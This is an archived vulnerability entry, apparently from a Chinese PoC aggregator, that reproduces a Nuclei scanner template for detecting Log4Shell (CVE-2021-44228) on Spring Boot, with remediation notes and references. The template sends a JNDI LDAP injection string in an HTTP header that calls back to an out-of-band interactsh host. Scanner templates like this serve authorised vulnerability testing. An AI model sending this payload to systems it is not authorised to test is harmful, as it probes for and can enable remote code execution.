---
title: 'springboot-log4j-rce: Spring Boot - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: Spring Boot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/uHpYrLNbgJVSbSkGYIuu-Ms5sksiTjEGQ6_237iDYoJu8cTdFN5pjo5trG1sfvQtDLP4URrio5N2uT50uHXBk9w-Crs5HSBa8RfBs5Ft4Qk6R87QpolOhfE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-log4j-rce.yaml
- https://spring.io/blog/2021/12/10/log4j2-vulnerability-and-spring-boot
- https://github.com/jas502n/Log4j2-CVE-2021-44228
- https://www.sysdig.com/blog/exploit-detect-mitigate-log4j-cve
- https://checkmarx.com/blog/apache-log4j-remote-code-execution-cve-2021-44228/
- https://logging.apache.org/log4j/2.x/security.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.exploit-db.com/exploits/50592
- https://labs.snyk.io/resources/remote-code-execution-with-spring-boot-3-4-0-properties/
- https://reewardius.github.io/log4shell-templates/springboot-log4j-rce.yaml
---

# springboot-log4j-rce: Spring Boot - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uHpYrLNbgJVSbSkGYIuu-Ms5sksiTjEGQ6_237iDYoJu8cTdFN5pjo5trG1sfvQtDLP4URrio5N2uT50uHXBk9w-Crs5HSBa8RfBs5Ft4Qk6R87QpolOhfE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spring Boot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Spring Boot is susceptible to remote code execution via Apache Log4j.

## PoC

```yaml
id: springboot-log4j-rce

info:
  name: Spring Boot - Remote Code Execution (Apache Log4j)
  author: pdteam
  severity: critical
  description: Spring Boot is susceptible to remote code execution via Apache Log4j.
  remediation: Upgrade to Log4j 2.3.1 (for Java 6), 2.12.3 (for Java 7), or 2.17.0 (for Java 8 and later).
  reference:
    - https://logging.apache.org/log4j/2.x/security.html
    - https://www.lunasec.io/docs/blog/log4j-zero-day/
    - https://github.com/twseptian/Spring-Boot-Log4j-CVE-2021-44228-Docker-Lab
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-502
  metadata:
    max-request: 1
  tags: cve,cve2021,springboot,rce,oast,log4j,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        X-Api-Version: ${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.xapiversion.{{interactsh-url}}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a004730450221008755799d545ae22906d859e18c9e747cdf6397260f999266baa9c2b9bd534791022023e1e774ea84b58b8e7bc7c7548c2c1354faa85d8577a3d978834c54e3a88765:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_springboot-log4j-rce-spring-boot-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_springboot-log4j-rce-spring-boot-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-log4j-rce.yaml
- https://spring.io/blog/2021/12/10/log4j2-vulnerability-and-spring-boot
- https://github.com/jas502n/Log4j2-CVE-2021-44228
- https://www.sysdig.com/blog/exploit-detect-mitigate-log4j-cve
- https://checkmarx.com/blog/apache-log4j-remote-code-execution-cve-2021-44228/
- https://logging.apache.org/log4j/2.x/security.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.exploit-db.com/exploits/50592
- https://labs.snyk.io/resources/remote-code-execution-with-spring-boot-3-4-0-properties/
- https://reewardius.github.io/log4shell-templates/springboot-log4j-rce.yaml
